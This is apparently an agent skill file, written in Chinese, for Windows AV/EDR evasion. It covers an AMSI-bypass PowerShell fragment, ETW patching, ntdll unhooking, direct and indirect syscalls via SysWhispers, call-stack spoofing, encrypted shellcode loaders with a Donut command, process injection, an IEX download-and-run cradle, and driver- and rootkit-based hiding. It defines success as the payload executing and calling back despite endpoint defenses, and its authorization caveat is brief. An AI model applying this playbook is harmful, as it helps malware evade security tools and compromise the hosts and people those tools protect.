---
name: windows-evasion-internals
description: Windows 免杀与内核——载荷要在 Windows 落地且不被拦时用：AMSI/ETW 补丁、EDR unhook、直接系统调用、加载器与驱动。
category: system
layer: technique
tags: [windows, evasion, amsi, etw, edr, syscall, shellcode, rootkit, kernel]
---

# 技能：Windows 免杀与内核面

> **加载判据**：只在「载荷必须在 Windows 主机上执行、且目标有 AV/EDR」时加载。
## 判据：什么时候需要这一层

- 执行回显里出现 `Access is denied`、`操作已被阻止`、进程秒退、无输出退出码非 0
- 主机上有 EDR 进程（`MsMpEng.exe`、`CSFalconService.exe`、`SentinelAgent.exe`、`ekrn.exe`、`360tray.exe`）
- PowerShell 命令被拦但 `cmd` 能跑（典型 AMSI 命中）

先分诊：**是 AV 静态查杀（文件一落地就没了）、AMSI 脚本检查（ps1 被拦）、EDR 行为拦截（进程起了但被杀）、还是应用白名单（根本起不来）**。四类对应完全不同的绕法。

## 一、AMSI（PowerShell/.NET 脚本被拦）

```powershell
# 内存 patch amsi.dll!AmsiScanBuffer，返回 0x80070057(E_INVALIDARG) 让扫描"无效"
$a=[Ref].Assembly.GetTypes()|?{$_.Name -like "*iUtils"};$b=$a.GetFields('NonPublic,Static')|?{$_.Name -like "*Context"};[Int32]$c=$b.GetValue($null);$d=[IntPtr]::Zero
# 更稳的做法：反射加载自写 patch stub，或走 CLR 层 hook
```

要点：
- **反射加载**（不落盘）比"内联命令"稳定：把脚本 `IEX (New-Object Net.WebClient).DownloadString(...)` 换成 `[Reflection.Assembly]::Load($bytes)` 形态
- **版本降级**：`powershell -version 2` 在部分主机的 AMSI 未覆盖（老系统），可用但会留事件日志
- 被公开收录的 patch 字符串有签名，**改大小写、拆字符串、编码后再拼**才有意义

## 二、ETW（行为遥测上报）

```c
// Patch EtwEventWrite → 直接 ret，让 .NET/PS 的 provider 报文不再落地
// 用 SysWhispers 生成的直接系统调用改内存保护，避免 VirtualProtect 被 hook
```

- 除了 `EtwEventWrite`，还有 `EtwEventWriteFull`、`.NET` 的 `EventSource` provider：只补一个函数等于没补
- 关 .NET 遥测：`[System.Diagnostics.Tracing.EventSource]::Current` 相关 provider 停用
- **副作用**：ETW 关掉后部分 EDR 会因"遥测缺失"直接告警，属于权衡

## 三、EDR Unhook / 直接系统调用

```text
# 三类做法，隐蔽性与稳定性递增
1. 从磁盘重新映射一份干净的 ntdll，覆盖被 hook 的 .text（简单但拦得到）
2. 只恢复关键函数（NtCreateThreadEx/NtAllocateVirtualMemory/NtWriteVirtualMemory）
3. 直接/间接系统调用：自己解析 SSN 后 syscall 进入内核，完全绕开用户态 hook
```

```bash
# SysWhispers3：生成 syscalls.h/.c/.asm
python3 syswhispers.py --preset common -o syscalls
# 间接 syscall（jmp 到 ntoskrnl 的 syscall;ret 附近）比直接 syscall 更抗"非 ntdll 地址发起 syscall"的检测
```

**Call Stack Spoof**：调用栈里出现无模块归属的返回地址是最常见的检出原因，构造合法栈帧比换 syscall 手法更有效。

## 四、Shellcode 加载器

| 级别 | 做法 | 说明 |
|---|---|---|
| 1 | `VirtualAlloc` + `CreateThread` | 几乎必被拦，只用来验证入口 |
| 2 | AES/RC4 加密 + 运行时解密 | 绕过静态特征，运行时仍可能被行为拦 |
| 3 | 分离加载（远端拉 payload） | 文件里无 payload 特征 |
| 4 | 反射加载（sRDI） | DLL → 位置无关 shellcode |
| 5 | Donut（PE → shellcode） | `donut -a 2 -e 3 -o out.bin in.exe`（-a 2=AMD64，-e 3=随机加密） |
| 6 | Sleep Mask + 栈加密 | 睡眠期把 payload 加密，躲内存扫描 |

进程注入变种（`CreateRemoteThread` / `APC` / `Thread Hijack` / `Process Hollowing`）按目标 EDR 覆盖选，越"新"越不一定越好——**越冷门的注入方式越容易被"低 prevalence"规则命中**。

## 五、内核与虚拟化面

- **驱动**：`IOCTL` 通信 + 回调（`PsSetCreateProcessNotifyRoutineEx`）可做进程/文件隐藏；`PatchGuard` 会检测 SSDT/IDT 改动，改核心结构必崩
- **Hypervisor 逃逸**：先判是否在虚拟化环境（`systeminfo`、`CPUID` hypervisor bit、`/sys/class/dmi/id/product_name`），再找设备面（QEMU `e1000`/`virtio`、VMware SVGA）的已知 CVE；多数逃逸需要"已在同一宿主的特权 guest"前提，别当远程面用
- **DMA**：需要 Thunderbolt/PCIe 直通硬件 + MemProcFS/LeechCore，属物理接入场景
- **Rootkit**：用户态 `LD_PRELOAD`（Linux）/ IAT hook（Windows）先验证；内核态 LKM 隐藏文件/进程只在授权且明确要求时做，且必须留完整回滚说明

## 判据与记录

- 免杀成功 = **载荷真实执行并回连/回显**，不是"VirusTotal 0 检出"（VT 结果与目标 EDR 无关）
- 每次失败都记下**被拦位置**（落地被杀 / 起进程被杀 / 联网被杀），这是选择下一层手法的唯一依据
- 属于高风险动作：必须在授权主机上做，且优先用**内存态**（不落盘）减少对目标的持久影响

## 常见坑

- 先上全套链导致分不清失败层级（最常见的时间黑洞）
- 只补 `AmsiScanBuffer` 不管 ETW，脚本没被 AV 拦却被 EDR 报
- 用"已知签名 payload"一遍遍试：特征库早就收录，换壳不如换手法
- 忽略了 **AppLocker/WDAC**：白名单环境下所有注入都是空转，得走 LOLBin 与应用自身的加载路径

## 相关技能

- 落地入口与权限：`../windows-privilege-escalation/SKILL.md`、`../windows-av-evasion/SKILL.md`
- 内核漏洞利用（另一条路）：`../kernel-exploitation/SKILL.md`
- 横向与凭据：`../windows-lateral-movement/SKILL.md`、`../ntlm-relay-coercion/SKILL.md`
